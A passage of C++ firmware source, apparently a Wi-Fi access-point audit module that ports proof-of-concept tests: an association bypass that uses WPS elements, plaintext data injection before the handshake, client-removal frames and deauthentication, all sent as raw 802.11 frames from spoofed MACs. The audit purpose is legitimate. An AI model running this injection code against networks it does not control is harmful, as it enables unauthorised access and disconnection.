#include "mtpoc.h"

#ifndef LITE_VERSION

#include "core/display.h"
#include "core/mykeyboard.h"
#include "core/scrollableTextArea.h"
#include "core/sd_functions.h"
#include "core/utils.h"
#include "core/wifi/webInterface.h"
#include "core/wifi/wifi_common.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "mbedtls/aes.h"
#include "nvs_flash.h"
#include <Arduino.h>
#include <WiFi.h>
#include <globals.h>
#include <string.h>
#include <vector>

extern bool showHiddenNetworks; // defined in WifiMenu.cpp

namespace {

constexpr uint8_t STA_BASE[6] = {0x02, 0x00, 0x00, 0x00, 0x01, 0x01};
constexpr size_t VARIANT_COUNT = 4;
constexpr size_t DATA_STA_INDEX = VARIANT_COUNT;
constexpr size_t PMK_STA_INDEX = VARIANT_COUNT + 1;
constexpr size_t STA_COUNT = VARIANT_COUNT + 2;
constexpr uint16_t ETYPE_ARP = 0x0806;
constexpr uint16_t ETYPE_EAPOL = 0x888e;

const uint8_t LLC_SNAP[] = {0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00};

const uint8_t RATES[] = {
    0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x0c, 0x12,
    0x18, 0x24, 0x32, 0x04, 0x30, 0x48, 0x60, 0x6c,
};

const uint8_t TAIL[] = {
    0x2d, 0x1a, 0xef, 0x09, 0x17, 0xff, 0xff, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x7f, 0x08, 0x04, 0x00,
    0x08, 0x00, 0x00, 0x00, 0x00, 0x40, 0xdd, 0x07,
    0x00, 0x50, 0xf2, 0x02, 0x00, 0x01, 0x00,
};

const uint8_t WSC_SHORT[] = {
    0xdd, 0x0e, 0x00, 0x50, 0xf2, 0x04, 0x10, 0x4a,
    0x00, 0x01, 0x10, 0x10, 0x3a, 0x00, 0x01, 0x01,
};

const uint8_t WSC_MIN[] = {0xdd, 0x04, 0x00, 0x50, 0xf2, 0x04};

const uint8_t WSC_LONG[] = {
    0xdd, 0x1d, 0x00, 0x50, 0xf2, 0x04, 0x10, 0x4a,
    0x00, 0x01, 0x10, 0x10, 0x3a, 0x00, 0x01, 0x00,
    0x10, 0x08, 0x00, 0x02, 0x31, 0x48, 0x10, 0x47,
    0x00, 0x10, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
};

const uint8_t LLC_EAPOL[] = {0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8e};

const uint8_t RSN_PSK_PMF[] = {
    0x30, 0x14, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x04,
    0x01, 0x00, 0x00, 0x0f, 0xac, 0x04, 0x01, 0x00,
    0x00, 0x0f, 0xac, 0x02, 0x80, 0x00,
};

const char *VARIANT_NAMES[VARIANT_COUNT] = {
    "A RSN+TAIL",
    "B RSN+TAIL+WSC",
    "C TAIL+WSC",
    "D TAIL",
};

struct TargetInfo {
    String ssid;
    uint8_t bssid[6] = {};
    int32_t channel = 0;
    int32_t rssi = 0;
    int authMode = 0;
    IPAddress localIp;
    IPAddress gatewayIp;
};

struct RxState {
    volatile bool authSeen = false;
    volatile uint16_t authStatus = 0xffff;
    volatile bool assocSeen = false;
    volatile uint16_t assocStatus = 0xffff;
    volatile uint16_t assocAid = 0;
    volatile bool dropSeen = false;
    volatile uint16_t dropReason = 0xffff;
    volatile bool dataSeen = false;
    volatile uint16_t dataEtherType = 0;
};

struct VictimState {
    volatile bool dropSeen = false;
    volatile uint16_t dropReason = 0xffff;
    volatile uint8_t dropSubtype = 0;
};

struct VariantResult {
    String label;
    bool txOk = false;
    bool authSeen = false;
    uint16_t authStatus = 0xffff;
    bool assocSeen = false;
    uint16_t assocStatus = 0xffff;
    uint16_t assocAid = 0;
    bool aborted = false;
};

RxState g_rx[STA_COUNT];
VictimState g_victim;
uint8_t g_targetBssid[6] = {};
uint8_t g_victimMac[6] = {};
uint8_t g_pmkSta[6] = {};

// PoC 02 clock capture: an ordinary EAPOL-Key message 1 (ANonce donor) and the
// latest beacon TSF from the target AP, plus a ring of protected data frames
// addressed to the zero-PMK probe station.
struct DonorM1 {
    volatile bool seen = false;
    volatile int64_t atUs = 0;
    uint8_t nonce[32] = {};
    uint8_t sta[6] = {};
};
struct BeaconStamp {
    volatile bool seen = false;
    volatile int64_t atUs = 0;
    uint8_t tsf[8] = {};
};
DonorM1 g_donor;
BeaconStamp g_beacon;

// RSN element parsed out of the target's beacon: which AKM suites it offers and
// whether 802.11w PMF is capable/required. Decides which mtpoc paths can exist
// on this AP at all (PoC 02 SAE-via-WPS, PoC 03 stale SAE, PoC 09 PMF cat bit).
struct BeaconRsn {
    volatile bool seen = false;
    bool rsnSeen = false;
    bool wpaSeen = false;
    bool wpsSeen = false;
    bool pmfCapable = false;
    bool pmfRequired = false;
    uint8_t akms[8] = {};
    uint8_t akmCount = 0;
};
BeaconRsn g_beaconRsn;

// A protected action frame the AP sent to our station (PoC 09 detection).
volatile bool g_pmfReplySeen = false;

constexpr size_t PROT_RING_SIZE = 10;
constexpr size_t PROT_FRAME_MAX = 400;
volatile uint8_t g_protBuf[PROT_RING_SIZE][PROT_FRAME_MAX];
volatile uint16_t g_protLen[PROT_RING_SIZE] = {};
volatile uint8_t g_protHead = 0;
volatile uint8_t g_protTail = 0;

void appendLe16(std::vector<uint8_t> &frame, uint16_t value) {
    frame.push_back(value & 0xff);
    frame.push_back((value >> 8) & 0xff);
}

void appendBytes(std::vector<uint8_t> &frame, const uint8_t *data, size_t len) {
    frame.insert(frame.end(), data, data + len);
}

String macToString(const uint8_t *mac) {
    char buf[18];
    snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X", mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
    return String(buf);
}

std::vector<uint8_t> staAddress(size_t index) {
    std::vector<uint8_t> sta(STA_BASE, STA_BASE + sizeof(STA_BASE));
    sta[5] += index;
    return sta;
}

int staIndex(const uint8_t *addr) {
    if (memcmp(addr, STA_BASE, 5) != 0) return -1;
    int idx = addr[5] - STA_BASE[5];
    return idx >= 0 && idx < (int)STA_COUNT ? idx : -1;
}

void rxCallback(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (buf == nullptr) return;

    const wifi_promiscuous_pkt_t *pkt = static_cast<const wifi_promiscuous_pkt_t *>(buf);
    const uint8_t *frame = pkt->payload;
    uint16_t len = pkt->rx_ctrl.sig_len;
    if (len < 26 || memcmp(frame + 10, g_targetBssid, 6) != 0) return;

    if (type == WIFI_PKT_MGMT && (frame[0] == 0xc0 || frame[0] == 0xa0) &&
        memcmp(frame + 4, g_victimMac, 6) == 0) {
        g_victim.dropSubtype = frame[0];
        g_victim.dropReason = frame[24] | (frame[25] << 8);
        g_victim.dropSeen = true;
    }

    if (type == WIFI_PKT_MGMT && frame[0] == 0x80 && len >= 32) {
        memcpy((void *)g_beacon.tsf, frame + 24, 8);
        g_beacon.atUs = esp_timer_get_time();
        g_beacon.seen = true;
        // Walk tagged parameters for the RSN element (and WPA vendor marker).
        g_beaconRsn.rsnSeen = g_beaconRsn.wpaSeen = g_beaconRsn.wpsSeen = false;
        g_beaconRsn.pmfCapable = g_beaconRsn.pmfRequired = false;
        g_beaconRsn.akmCount = 0;
        const uint8_t *p = frame + 36, *end = frame + len;
        while (p + 2 <= end) {
            uint8_t tag = p[0], tlen = p[1];
            if (p + 2 + tlen > end) break;
            const uint8_t *b = p + 2;
            if (tag == 0x30 && tlen >= 18 && !g_beaconRsn.rsnSeen) {
                g_beaconRsn.rsnSeen = true;
                uint16_t pcnt = b[6] | (b[7] << 8);
                size_t off = 8 + 4 * (size_t)pcnt;
                if (off + 2 <= (size_t)tlen) {
                    uint16_t acnt = b[off] | (b[off + 1] << 8);
                    off += 2;
                    for (uint16_t i = 0; i < acnt && off + 4 <= (size_t)tlen && g_beaconRsn.akmCount < 8;
                         i++, off += 4) {
                        if (b[off] == 0x00 && b[off + 1] == 0x0f && b[off + 2] == 0xac)
                            g_beaconRsn.akms[g_beaconRsn.akmCount++] = b[off + 3];
                    }
                    if (off + 2 <= (size_t)tlen) {
                        uint16_t caps = b[off] | (b[off + 1] << 8);
                        g_beaconRsn.pmfCapable = (caps & 0x80) != 0;
                        g_beaconRsn.pmfRequired = (caps & 0x40) != 0;
                    }
                }
            } else if (tag == 0xdd && tlen >= 4 && b[0] == 0x00 && b[1] == 0x50 && b[2] == 0xf2) {
                if (b[3] == 0x01) g_beaconRsn.wpaSeen = true;
                if (b[3] == 0x04) g_beaconRsn.wpsSeen = true;
            }
            p += 2 + tlen;
        }
        g_beaconRsn.seen = true;
    }

    // PoC 09: protected action frame addressed to the (PMF) victim station.
    if (type == WIFI_PKT_MGMT && frame[0] == 0xd0 && (frame[1] & 0x40) && !(frame[1] & 0x08) &&
        memcmp(frame + 4, g_victimMac, 6) == 0)
        g_pmfReplySeen = true;

    if (type == WIFI_PKT_DATA && (frame[1] & 0x02)) {
        if (!(frame[1] & 0x40)) {
            // Plaintext FromDS data: look for an EAPOL-Key message 1 donor
            // (Key Ack + pairwise set, MIC clear) addressed to any station.
            for (uint16_t off = 24; off + 8 <= len && off <= 44; off++) {
                if (memcmp(frame + off, LLC_EAPOL, sizeof(LLC_EAPOL)) != 0) continue;
                const uint8_t *e = frame + off + 8;
                if (len - off - 8 < 99 || e[1] != 3) break;
                uint16_t info = ((uint16_t)e[5] << 8) | e[6];
                if ((info & 0x0188) != 0x0088) break;
                memcpy(g_donor.nonce, e + 17, 32);
                memcpy(g_donor.sta, frame + 4, 6);
                g_donor.atUs = esp_timer_get_time();
                g_donor.seen = true;
                break;
            }
        } else if (memcmp(frame + 4, g_pmkSta, 6) == 0 && len <= PROT_FRAME_MAX) {
            uint8_t next = (g_protHead + 1) % PROT_RING_SIZE;
            if (next != g_protTail) {
                memcpy((void *)g_protBuf[g_protHead], frame, len);
                g_protLen[g_protHead] = len;
                g_protHead = next;
            }
        }
    }

    int idx = staIndex(frame + 4);
    if (idx < 0) return;

    if (type == WIFI_PKT_DATA) {
        if (!(frame[1] & 0x02)) return; // only FromDS (AP -> STA)
        g_rx[idx].dataSeen = true;
        for (uint16_t off = 24; off + 8 <= len && off <= 44; off++) {
            if (memcmp(frame + off, LLC_SNAP, sizeof(LLC_SNAP)) == 0) {
                g_rx[idx].dataEtherType = ((uint16_t)frame[off + 6] << 8) | frame[off + 7];
                break;
            }
        }
        return;
    }
    if (type != WIFI_PKT_MGMT) return;

    if (frame[0] == 0xb0 && len >= 30) {
        g_rx[idx].authStatus = frame[28] | (frame[29] << 8);
        g_rx[idx].authSeen = true;
    } else if (frame[0] == 0x10 && len >= 30) {
        g_rx[idx].assocStatus = frame[26] | (frame[27] << 8);
        g_rx[idx].assocAid = (frame[28] | (frame[29] << 8)) & 0x3fff;
        g_rx[idx].assocSeen = true;
    } else if (frame[0] == 0xc0 && len >= 26) {
        g_rx[idx].dropReason = frame[24] | (frame[25] << 8);
        g_rx[idx].dropSeen = true;
    }
}

void resetSlot(size_t i) {
    g_rx[i].authSeen = false;
    g_rx[i].authStatus = 0xffff;
    g_rx[i].assocSeen = false;
    g_rx[i].assocStatus = 0xffff;
    g_rx[i].assocAid = 0;
    g_rx[i].dropSeen = false;
    g_rx[i].dropReason = 0xffff;
    g_rx[i].dataSeen = false;
    g_rx[i].dataEtherType = 0;
}

void resetRx() {
    for (size_t i = 0; i < STA_COUNT; i++) resetSlot(i);
}

std::vector<uint8_t> mgmtHeader(uint16_t frameControl, const std::vector<uint8_t> &sta, uint16_t sequence) {
    std::vector<uint8_t> frame;
    frame.reserve(96);
    appendLe16(frame, frameControl);
    appendLe16(frame, 0);
    appendBytes(frame, g_targetBssid, sizeof(g_targetBssid));
    appendBytes(frame, sta.data(), sta.size());
    appendBytes(frame, g_targetBssid, sizeof(g_targetBssid));
    appendLe16(frame, (sequence & 0x0fff) << 4);
    return frame;
}

std::vector<uint8_t> buildAuth(const std::vector<uint8_t> &sta, uint16_t alg = 0) {
    std::vector<uint8_t> frame = mgmtHeader(0x00b0, sta, 1);
    appendLe16(frame, alg);
    appendLe16(frame, 1);
    appendLe16(frame, 0);
    return frame;
}

std::vector<uint8_t> buildAssoc(const std::vector<uint8_t> &sta, const String &ssid, size_t variant) {
    std::vector<uint8_t> frame = mgmtHeader(0x0000, sta, 2);
    appendLe16(frame, 0x1431);
    appendLe16(frame, 10);
    frame.push_back(0);
    frame.push_back((uint8_t)ssid.length());
    appendBytes(frame, reinterpret_cast<const uint8_t *>(ssid.c_str()), ssid.length());
    appendBytes(frame, RATES, sizeof(RATES));

    if (variant == 0 || variant == 1) appendBytes(frame, RSN_PSK_PMF, sizeof(RSN_PSK_PMF));
    appendBytes(frame, TAIL, sizeof(TAIL));
    if (variant == 1 || variant == 2) appendBytes(frame, WSC_SHORT, sizeof(WSC_SHORT));
    return frame;
}

std::vector<uint8_t> buildDeauth(const std::vector<uint8_t> &sta, uint16_t sequence) {
    std::vector<uint8_t> frame = mgmtHeader(0x00c0, sta, sequence);
    appendLe16(frame, 3);
    return frame;
}

void appendBe16(std::vector<uint8_t> &frame, uint16_t value) {
    frame.push_back((value >> 8) & 0xff);
    frame.push_back(value & 0xff);
}

// Unencrypted ToDS data frame (Protected bit clear), like mtpoc data_to_ap().
std::vector<uint8_t> buildDataToAp(
    const std::vector<uint8_t> &sta, const uint8_t *dst, uint16_t etherType, const uint8_t *payload,
    size_t payloadLen, uint16_t sequence
) {
    std::vector<uint8_t> frame;
    frame.reserve(36 + payloadLen);
    appendLe16(frame, 0x0108);
    appendLe16(frame, 0);
    appendBytes(frame, g_targetBssid, sizeof(g_targetBssid));
    appendBytes(frame, sta.data(), sta.size());
    appendBytes(frame, dst, 6);
    appendLe16(frame, (sequence & 0x0fff) << 4);
    appendBytes(frame, LLC_SNAP, sizeof(LLC_SNAP));
    appendBe16(frame, etherType);
    appendBytes(frame, payload, payloadLen);
    return frame;
}

std::vector<uint8_t>
buildArpRequest(const std::vector<uint8_t> &sta, const IPAddress &senderIp, const IPAddress &targetIp, uint16_t seq) {
    const uint8_t broadcast[6] = {0xff, 0xff, 0xff, 0xff, 0xff, 0xff};
    uint8_t arp[28] = {0x00, 0x01, 0x08, 0x00, 0x06, 0x04, 0x00, 0x01};
    memcpy(arp + 8, sta.data(), 6);
    for (int i = 0; i < 4; i++) {
        arp[14 + i] = senderIp[i];
        arp[24 + i] = targetIp[i];
    }
    return buildDataToAp(sta, broadcast, ETYPE_ARP, arp, sizeof(arp), seq);
}

std::vector<uint8_t> buildEapolStart(const std::vector<uint8_t> &sta) {
    const uint8_t body[4] = {2, 1, 0, 0};
    return buildDataToAp(sta, g_targetBssid, ETYPE_EAPOL, body, sizeof(body), 8);
}

// PoC 08: one 4-address QoS data frame; addr4 = victim whose record is removed.
std::vector<uint8_t> buildFourAddrFrame(const std::vector<uint8_t> &sta, const uint8_t *victim) {
    const uint8_t body[] = {
        0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8e, // LLC/SNAP + EAPOL ethertype
        0x01, 0x01, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
        0x88, 0x8e,
    };
    std::vector<uint8_t> frame;
    frame.reserve(64);
    appendLe16(frame, 0x0388); // QoS data, ToDS|FromDS
    appendLe16(frame, 0);
    appendBytes(frame, g_targetBssid, sizeof(g_targetBssid));
    appendBytes(frame, sta.data(), sta.size());
    appendBytes(frame, g_targetBssid, sizeof(g_targetBssid));
    appendLe16(frame, 0x1000); // seq
    appendBytes(frame, victim, 6);
    appendLe16(frame, 0); // QoS control
    appendBytes(frame, body, sizeof(body));
    return frame;
}

bool sendFrame(const std::vector<uint8_t> &frame) {
    if (frame.size() < 24 || memcmp(frame.data() + 4, g_targetBssid, 6) != 0) return false;
    esp_err_t err = wifiRawTx(WIFI_IF_STA, frame.data(), frame.size());
    if (err != ESP_OK) Serial.printf("MTPoC raw TX failed: %d\n", err);
    return err == ESP_OK;
}

bool waitFor(volatile bool &flag, uint32_t timeoutMs, bool &aborted) {
    uint32_t start = millis();
    while (millis() - start < timeoutMs) {
        if (flag) return true;
        if (check(EscPress)) {
            aborted = true;
            return false;
        }
        vTaskDelay(pdMS_TO_TICKS(5));
    }
    return false;
}

bool waitForData(size_t idx, uint16_t etherType, uint32_t timeoutMs, bool &aborted) {
    uint32_t start = millis();
    while (millis() - start < timeoutMs) {
        if (g_rx[idx].dataSeen && (etherType == 0 || g_rx[idx].dataEtherType == etherType)) return true;
        if (check(EscPress)) {
            aborted = true;
            return false;
        }
        vTaskDelay(pdMS_TO_TICKS(5));
    }
    return false;
}

bool findTarget(TargetInfo &target) {
    drawMainBorderWithTitle("MTPoC Audit");
    padprintln("Checking connected network...");
    if (!WiFi.isConnected() && !wifiConnectMenu(WIFI_STA)) return false;

    uint8_t *bssid = WiFi.BSSID();
    if (bssid == nullptr || WiFi.channel() <= 0) return false;

    target.ssid = WiFi.SSID();
    memcpy(target.bssid, bssid, sizeof(target.bssid));
    memcpy(g_targetBssid, target.bssid, sizeof(g_targetBssid));
    target.channel = WiFi.channel();
    target.rssi = WiFi.RSSI();
    target.authMode = 0;
    target.localIp = WiFi.localIP();
    target.gatewayIp = WiFi.gatewayIP();
    return true;
}

bool startRadio(uint8_t channel) {
    cleanlyStopWebUiForWiFiFeature();
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    wifiDisconnect();
    delay(100);

    ensureWifiPlatform();
    nvs_flash_init();
    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    esp_err_t err = esp_wifi_init(&cfg);
    if (err != ESP_OK && err != ESP_ERR_WIFI_INIT_STATE) return false;

    esp_wifi_set_storage(WIFI_STORAGE_RAM);
    if (esp_wifi_set_mode(WIFI_MODE_STA) != ESP_OK) return false;
    err = esp_wifi_start();
    if (err != ESP_OK && err != ESP_ERR_WIFI_INIT_STATE) return false;

    wifi_promiscuous_filter_t filter = {};
    filter.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
    esp_wifi_set_promiscuous_filter(&filter);
    resetRx();
    esp_wifi_set_promiscuous_rx_cb(rxCallback);
    esp_wifi_set_promiscuous(true);
    return esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE) == ESP_OK;
}

void stopRadio() {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    esp_wifi_stop();
    wifiDisconnect();
}

// Promiscuous RX + raw TX on top of the LIVE station connection.
// Used by the self-victim removal tests, where tearing the connection
// down would remove the victim before the test even starts.
bool startConnectedRadio() {
    wifi_promiscuous_filter_t filter = {};
    filter.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
    esp_wifi_set_promiscuous_filter(&filter);
    resetRx();
    g_victim.dropSeen = false;
    g_victim.dropReason = 0xffff;
    g_victim.dropSubtype = 0;
    esp_wifi_set_promiscuous_rx_cb(rxCallback);
    return esp_wifi_set_promiscuous(true) == ESP_OK;
}

void stopConnectedRadio() {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
}

String statusText(bool seen, uint16_t status) {
    return seen ? String(status) : String("timeout");
}

// Every report is also persisted under /BruceMtpoc on the SD card (or
// LittleFS when no card is mounted) so audit results survive the session.
void saveTextReport(const String &title, const String &body) {
    FS *fs = nullptr;
    if (!getFsStorage(fs)) {
        Serial.println("[mtpoc] report not saved: no SD card and no LittleFS space");
        return;
    }
    String name = title;
    name.toLowerCase();
    name.replace(" ", "_");
    File f = createNewFile(fs, "/BruceMtpoc", name + ".txt");
    if (!f) {
        Serial.println("[mtpoc] report not saved: cannot create file");
        return;
    }
    f.print(body);
    f.close();
    Serial.println(String("[mtpoc] report saved: ") + f.name());
}

bool runVariant(size_t index, const TargetInfo &target, VariantResult &result) {
    result.label = VARIANT_NAMES[index];
    std::vector<uint8_t> sta = staAddress(index);
    resetSlot(index);

    result.txOk = sendFrame(buildAuth(sta));
    if (!result.txOk || !waitFor(g_rx[index].authSeen, 1000, result.aborted)) return !result.aborted;

    result.authSeen = true;
    result.authStatus = g_rx[index].authStatus;
    if (result.authStatus != 0) {
        Serial.printf("[mtpoc] %s auth=%u (refused)\n", result.label.c_str(), result.authStatus);
        return true;
    }

    result.txOk = sendFrame(buildAssoc(sta, target.ssid, index));
    if (!result.txOk || !waitFor(g_rx[index].assocSeen, 1500, result.aborted)) return !result.aborted;

    result.assocSeen = true;
    result.assocStatus = g_rx[index].assocStatus;
    result.assocAid = g_rx[index].assocAid;
    Serial.printf(
        "[mtpoc] %s auth=0 assoc=%s\n", result.label.c_str(), statusText(result.assocSeen, result.assocStatus).c_str()
    );
    return true;
}

void drawProgress(const TargetInfo &target, const std::vector<VariantResult> &results) {
    drawMainBorderWithTitle("MTPoC Audit");
    padprintln("SSID: " + target.ssid);
    padprintln("BSSID: " + macToString(target.bssid));
    padprintln("Channel: " + String(target.channel));
    padprintln("Scope: connected AP only");
    padprintln("");
    for (const VariantResult &result : results) {
        padprintln(
            result.label + " auth=" + statusText(result.authSeen, result.authStatus) +
            " assoc=" + statusText(result.assocSeen, result.assocStatus)
        );
    }
    padprintln("");
    padprintln("ESC aborts");
}

void cleanupStations() {
    for (size_t i = 0; i < STA_COUNT; i++) sendFrame(buildDeauth(staAddress(i), 3 + i));
    delay(200);
}

String verdictFor(const std::vector<VariantResult> &results) {
    if (results.size() < VARIANT_COUNT) return "INCOMPLETE: audit stopped before all variants";

    bool accepted[VARIANT_COUNT] = {};
    for (const VariantResult &result : results) {
        size_t idx = &result - results.data();
        accepted[idx] = result.assocSeen && result.assocStatus == 0;
    }

    // Only variant C (TAIL+WSC, no RSN element) proves the bypass: on a
    // PSK network an assoc without RSN must be refused, accepting it means
    // the WPS IE path skips RSN validation. Variant B accepted is normal
    // WPA2 behaviour unless A (same RSN without WSC) was refused.
    if (accepted[3]) return "INCONCLUSIVE: unprotected association was accepted";
    if (accepted[2]) return "AFFECTED: WPS IE association bypass reproduced (no-RSN assoc accepted)";
    if (accepted[1] && !accepted[0]) return "AFFECTED: RSN assoc only accepted when WSC IE present";
    if (accepted[1])
        return "WEAK MATCH: WSC-carrying assoc accepted but only with an advertised RSN; "
               "the no-RSN bypass variant was refused";
    return "NOT REPRODUCED: bypass variants were refused";
}

void showReport(const TargetInfo &target, const std::vector<VariantResult> &results) {
    String report = "Target: " + target.ssid + "\n";
    report += "BSSID: " + macToString(target.bssid) + "\n";
    report += "Channel: " + String(target.channel) + "  RSSI: " + String(target.rssi) + " dBm\n";
    report += "Scope: connected AP only\n\n";

    for (const VariantResult &result : results) {
        report += result.label + "\n";
        report += "  auth: " + statusText(result.authSeen, result.authStatus) + "\n";
        report += "  assoc: " + statusText(result.assocSeen, result.assocStatus);
        if (result.assocSeen && result.assocStatus == 0) report += "  AID=" + String(result.assocAid);
        report += "\n";
    }

    String verdict = verdictFor(results);
    Serial.println("[mtpoc] VERDICT: " + verdict);
    report += "\n" + verdict + "\n\n";
    report += "Safe port: mtpoc PoC 01 + PoC 04 probes only.\nNo crash, client-removal, zero-PMK or DHCP tests.\n";

    saveTextReport("mtpoc_audit", report);
    ScrollableTextArea area("MTPoC result");
    area.fromString(report);
    area.show();
}

void runAudit(const TargetInfo &target) {
    std::vector<VariantResult> results;
    drawProgress(target, results);

    if (!startRadio((uint8_t)target.channel)) {
        displayError("Wi-Fi radio start failed", true);
        return;
    }

    for (size_t i = 0; i < VARIANT_COUNT; i++) {
        VariantResult result;
        if (!runVariant(i, target, result)) break;
        results.push_back(result);
        drawProgress(target, results);
        if (result.aborted) break;
        delay(300);
    }

    cleanupStations();
    stopRadio();
    drawProgress(target, results);
    delay(500);
    showReport(target, results);
}

// ---- PoC 04: unencrypted data accepted from an associated station pre-handshake ----

struct DataTestResult {
    bool aborted = false;
    bool associated = false;
    int assocVariant = -1;
    uint16_t assocAid = 0;
    bool eapolSeen = false;
    bool arpReplySeen = false;
    bool otherDataSeen = false;
};

bool assocViaBypass(const TargetInfo &target, DataTestResult &result) {
    static const size_t bypassVariants[] = {1, 2}; // RSN+TAIL+WSC, then TAIL+WSC
    for (size_t variant : bypassVariants) {
        resetSlot(DATA_STA_INDEX);
        std::vector<uint8_t> sta = staAddress(DATA_STA_INDEX);

        if (!sendFrame(buildAuth(sta))) return false;
        if (!waitFor(g_rx[DATA_STA_INDEX].authSeen, 1000, result.aborted)) {
            if (result.aborted) return false;
            continue;
        }
        if (g_rx[DATA_STA_INDEX].authStatus != 0) {
            Serial.printf("[mtpoc] data-test auth refused status=%u\n", g_rx[DATA_STA_INDEX].authStatus);
            return true;
        }

        if (!sendFrame(buildAssoc(sta, target.ssid, variant))) return false;
        if (!waitFor(g_rx[DATA_STA_INDEX].assocSeen, 1500, result.aborted)) {
            if (result.aborted) return false;
            continue;
        }
        Serial.printf(
            "[mtpoc] data-test assoc variant %s status=%s\n", VARIANT_NAMES[variant],
            statusText(g_rx[DATA_STA_INDEX].assocSeen, g_rx[DATA_STA_INDEX].assocStatus).c_str()
        );
        if (g_rx[DATA_STA_INDEX].assocSeen && g_rx[DATA_STA_INDEX].assocStatus == 0) {
            result.associated = true;
            result.assocVariant = (int)variant;
            result.assocAid = g_rx[DATA_STA_INDEX].assocAid;
            return true;
        }
    }
    return true;
}

void runDataTest(const TargetInfo &target) {
    drawMainBorderWithTitle("MTPoC Data Test");
    padprintln("SSID: " + target.ssid);
    padprintln("BSSID: " + macToString(target.bssid));
    padprintln("Probing pre-handshake data path...");
    padprintln("ESC aborts");
    Serial.println("[mtpoc] data-test: starting (PoC 04 port)");

    DataTestResult result;
    if (!startRadio((uint8_t)target.channel)) {
        displayError("Wi-Fi radio start failed", true);
        return;
    }

    std::vector<uint8_t> sta = staAddress(DATA_STA_INDEX);
    if (!assocViaBypass(target, result)) result.aborted = true;

    if (result.associated) {
        // Probe 1: EAPOL-Start; a 0x888e frame back means the AP opened a 4-way
        // handshake with a station that never proved the passphrase.
        resetSlot(DATA_STA_INDEX);
        sendFrame(buildEapolStart(sta));
        result.eapolSeen = waitForData(DATA_STA_INDEX, ETYPE_EAPOL, 2000, result.aborted);
        Serial.printf("[mtpoc] data-test: EAPOL-Start -> msg1 %s\n", result.eapolSeen ? "SEEN" : "not seen");

        // Probe 2: three unencrypted ARP who-has requests. Any data frame
        // delivered back to the unkeyed station means the plaintext path works.
        // Skipped when the device is not connected to the target: without its
        // subnet the ARP request is meaningless anyway.
        if (!result.aborted && (uint32_t)target.gatewayIp == 0) {
            Serial.println("[mtpoc] data-test: ARP probe skipped (not connected to target)");
        } else if (!result.aborted) {
            g_rx[DATA_STA_INDEX].dataSeen = false;
            g_rx[DATA_STA_INDEX].dataEtherType = 0;
            for (int k = 0; k < 3; k++) {
                sendFrame(buildArpRequest(sta, target.localIp, target.gatewayIp, 0x20 + k));
                delay(60);
            }
            bool anyData = waitForData(DATA_STA_INDEX, 0, 2500, result.aborted);
            result.arpReplySeen = anyData && g_rx[DATA_STA_INDEX].dataEtherType == ETYPE_ARP;
            result.otherDataSeen = anyData && !result.arpReplySeen;
            if (result.eapolSeen == false && anyData && g_rx[DATA_STA_INDEX].dataEtherType == ETYPE_EAPOL) {
                result.eapolSeen = true;
            }
            Serial.printf(
                "[mtpoc] data-test: ARP reply %s, other data %s\n", result.arpReplySeen ? "SEEN" : "not seen",
                result.otherDataSeen ? "seen" : "not seen"
            );
        }

        sendFrame(buildDeauth(sta, 9));
    }

    cleanupStations();
    stopRadio();

    String verdict;
    if (result.aborted) verdict = "INCOMPLETE: aborted by user";
    else if (!result.associated) verdict = "INCONCLUSIVE: bypass association refused";
    else if (result.arpReplySeen) verdict = "AFFECTED: plaintext data path works pre-handshake (ARP reply delivered)";
    else if (result.otherDataSeen || result.eapolSeen)
        verdict = "AFFECTED: AP delivered unprotected data to unkeyed station";
    else verdict = "NOT REPRODUCED over the air (check AP ARP table to confirm)";
    Serial.println("[mtpoc] DATA-TEST VERDICT: " + verdict);

    String report = "Pre-auth data test (mtpoc PoC 04)\n\n";
    report += "Assoc via WSC bypass: " + String(result.associated ? "accepted (variant " + String(result.assocVariant) + ")" : "refused") + "\n";
    if (result.associated) report += "AID: " + String(result.assocAid) + "\n";
    report += "EAPOL-Start -> msg1: " + String(result.eapolSeen ? "seen" : "not seen") + "\n";
    report += (uint32_t)target.gatewayIp == 0
                  ? "ARP probe: skipped (not connected)\n"
                  : "ARP reply delivered: " + String(result.arpReplySeen ? "yes" : "no") + "\n";
    report += "Other data frames: " + String(result.otherDataSeen ? "yes" : "no") + "\n\n";
    report += verdict + "\n";

    ScrollableTextArea area("MTPoC data test");
    area.fromString(report);
    area.show();
}

// ---- PoC 07/08, self-victim form: the only client removed is our own link ----

String dropKind(uint8_t subtype) {
    return subtype == 0xc0 ? "Deauthentication" : "Disassociation";
}

// After the injection, the AP only reveals the removed record when the victim
// transmits; poke it with unprotected ToDS frames and watch for class 2/3
// deauth/disassoc addressed to the victim.
bool watchVictimDrop(const std::vector<uint8_t> &victimSta, uint32_t timeoutMs, bool &aborted) {
    const uint8_t pokeBody[4] = {2, 1, 0, 0};
    uint32_t start = millis();
    uint32_t nextPoke = 0;
    while (millis() - start < timeoutMs) {
